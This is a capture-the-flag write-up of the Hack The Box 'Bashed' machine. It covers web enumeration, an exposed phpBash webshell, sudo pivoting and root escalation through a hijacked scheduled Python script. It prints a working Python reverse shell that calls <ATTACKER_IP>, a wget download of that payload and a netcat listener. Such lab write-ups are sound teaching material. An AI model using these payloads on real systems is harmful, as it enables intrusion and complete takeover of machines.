### Attack Path Summary

1. Enumerate the target and identify HTTP on port 80.
2. Fuzz web directories and discover `/dev`.
3. Access `phpbash.php` and obtain command execution as `www-data`.
4. Run `sudo -l` and discover passwordless command execution as `scriptmanager`.
5. Enumerate writable directories and inspect `/scripts`.
6. Identify the Python script and its root-owned output file.
7. Replace the script with a Python reverse shell.
8. Receive a root shell when the privileged scheduled task executes the modified script.

---

## 1. Initial Enumeration

I started with a full TCP port scan:

```bash
sudo nmap <TARGET_IP> -p- --min-rate 5000
```

The scan identified only one open port: TCP/80. I followed up with service-version detection and the default Nmap scripts:

```bash
sudo nmap <TARGET_IP> -p80 -sV -sC
```

The relevant output was:

![NMAP Enumeration](Images/Image1.png)

With only HTTP exposed, I moved on to inspecting the website. The page was titled **Arrexel's Development Site** and appeared to be a development site rather than a finished application.

![Web APP page](Images/Image2.png)

That made directory enumeration a useful next step: development directories and forgotten tools can sometimes expose functionality that was not intended to be publicly accessible.

## 2. Web Directory Enumeration

I used Gobuster with the SecLists `big.txt` wordlist:

```bash
gobuster dir -u http://<TARGET_IP>/ -w /usr/share/seclists/Discovery/Web-Content/big.txt
```

The scan returned several directories:

![Gobuster results](Images/Image3.png)

Most paths looked like ordinary website resources. The `/dev` directory was more interesting because it suggested development-related content.

Browsing to `/dev` revealed `phpbash.php`. When I opened it, the page presented a browser-based shell. This was the key finding from web enumeration: a development tool had been left accessible through the public website.

## 3. Initial Foothold — phpBash

I used the webshell to check which account was executing commands:

```bash
whoami
```

The output was:

```text
www-data
```

![Webshell access check](Images/Image4.png)

The prompt also identified the host as `bashed`:

```text
www-data@bashed
:/var/www/html/dev#
```

This confirmed command execution as the Apache service account, `www-data`.

Rather than immediately looking for a kernel exploit or attempting to obtain a conventional reverse shell, I first checked the account's sudo permissions. That would show whether the current user had a route to execute commands as another local account.

## 4. Discovering the Sudo Rule

I ran:

```bash
sudo -l
```

The output showed:

![Sudo -l check](Images/Image5.png)

This was an important finding. The `www-data` account could run commands as `scriptmanager` without being prompted for a password.

I could therefore use `sudo -u scriptmanager` to inspect the system with that account's permissions. The next step was to identify directories that `scriptmanager` could write to.

## 5. Enumerating Writable Directories

I searched for writable directories:

```bash
sudo -u scriptmanager find / -type d -writable 2>/dev/null
```

Two interesting results were:

```text
/scripts
/home/scriptmanager
```

The `/scripts` directory stood out because it was a shared location for scripts and could potentially contain something executed by another account.

I listed its contents as `scriptmanager`:

```bash
sudo -u scriptmanager ls -la /scripts
```

The output was:

```text
total 16
drwxrwxr-- 2 scriptmanager scriptmanager 4096 Jun  2 2022 .
drwxr-xr-x 23 root          root          4096 Jun  2 2022 ..
-rw-r--r-- 1 scriptmanager scriptmanager   58 Dec  4 2017 test.py
-rw-r--r-- 1 root          root            12 Dec 16 03:07 test.txt
```

There were two files:

- `test.py`, owned by `scriptmanager`.
- `test.txt`, owned by `root`.

The ownership of the output file was particularly interesting. I inspected the Python script:

```bash
sudo -u scriptmanager cat /scripts/test.py
```

It contained:

```python
f = open("test.txt", "w")
f.write("testing 123!")
f.close
```

I also read the output file:

```bash
sudo -u scriptmanager cat /scripts/test.txt
```

Its contents were:

```text
testing 123!
```

![Script workflow](Images/Image6.png)

This suggested that a process was executing `test.py` with sufficient privileges to create or overwrite a root-owned file in `/scripts`. Since `scriptmanager` owned the Python script and could modify it, the script presented a potential privilege-escalation path.

**A clarification about the file permissions:** `test.txt` is root-owned, but it does not have the SUID bit set. The listing begins with `-rw-r--r--`, which identifies it as a regular file. The relevant clue is its root ownership and the apparent relationship between the script and its output—not SUID.

The line `f.close` in the original script references the close method without calling it. Python will still close the file when the process exits, which explains why the written content can appear in the output file.

## 6. Replacing the Script

Since `scriptmanager` owned `test.py` and could write to `/scripts`, I prepared a replacement Python script that would connect back to my attacking machine.

I created a local file named `test.py`:

```python
import socket
import subprocess
import os

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect(("<ATTACKER_IP>", 9001))

os.dup2(s.fileno(), 0)
os.dup2(s.fileno(), 1)
os.dup2(s.fileno(), 2)

subprocess.call(["/bin/sh", "-i"])
```

I then started a simple HTTP server from the directory containing the replacement script:

```bash
python3 -m http.server 8080
```

Back in the phpBash session, I used `wget` as `scriptmanager` to download the replacement and overwrite the existing file:

```bash
sudo -u scriptmanager wget http://<ATTACKER_IP>:8080/test.py -O /scripts/test.py
```

This replaced the original script with the reverse-shell version.

## 7. Obtaining the Root Shell

I started a Netcat listener on the port specified in the Python script:

```bash
nc -nvlp 9001
```

After the privileged task executed the modified script, the listener received a connection:

I checked the current identity:

```bash
whoami
```

The shell did not initially have a TTY, so I used Python to spawn an interactive Bash shell:

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
```

![Root shell identity check](Images/Image7.png)

The prompt confirmed the root context:

```text
root@bashed:/scripts#
```

At this point, I had obtained root access to the machine.

## 8. Retrieving the Flags

With a root shell, I searched for the flag files:

```bash
find / -type f -name user.txt 2>/dev/null
```

The user flag was located at:

```text
/home/arrexel/user.txt
```

I then searched for the root flag:

```bash
find / -type f -name root.txt 2>/dev/null
```

It was located at:

```text
/root/root.txt
```

![User and root flags](Images/Image8.png)

---

## Attack Path Summary

| Stage | Finding or action | Result |
|---|---|---|
| Enumeration | Nmap identified HTTP | Port 80 open |
| Web discovery | Gobuster found `/dev` | Exposed development directory |
| Initial foothold | Accessed `phpbash.php` | Command execution as `www-data` |
| User pivot | `sudo -l` | Passwordless commands as `scriptmanager` |
| Local enumeration | Found writable `/scripts` | Identified `test.py` |
| Privilege-escalation clue | Root-owned `test.txt` was produced by the script | Indication of privileged scheduled execution |
| Script replacement | Replaced `test.py` with a reverse shell | Callback triggered by privileged task |
| Final access | Checked `whoami` in callback shell | `root` |

## Key Takeaways

- **Enumerate web directories thoroughly.** The `/dev` directory exposed a development tool that provided immediate command execution.
- **Do not stop at the first shell.** The initial `www-data` account was limited, but checking `sudo -l` revealed a route to execute commands as `scriptmanager`.
- **Inspect writable directories and their contents.** The `/scripts` directory contained a Python script owned by `scriptmanager` and a root-owned output file.
- **Look for privileged automation.** A writable script that is executed by a higher-privileged scheduled task can turn a limited account into a privileged one.
- **Read file permissions carefully.** Root ownership does not mean a file has the SUID bit. The permission string must be checked before drawing that conclusion.
- **Preserve evidence for each step.** The `whoami` results document the progression from `www-data` to `root`.

## Notes and References

- The target IP and attacker IP are assigned for each HTB session. Replace `<TARGET_IP>` and `<ATTACKER_IP>` with the addresses for your own instance.
- This write-up documents the route used in my session: exposed phpBash, sudo access as `scriptmanager`, and replacement of a script in `/scripts` that was executed by a privileged scheduled task.
- [Hack The Box — Bashed](https://www.hackthebox.com/machines/bashed)
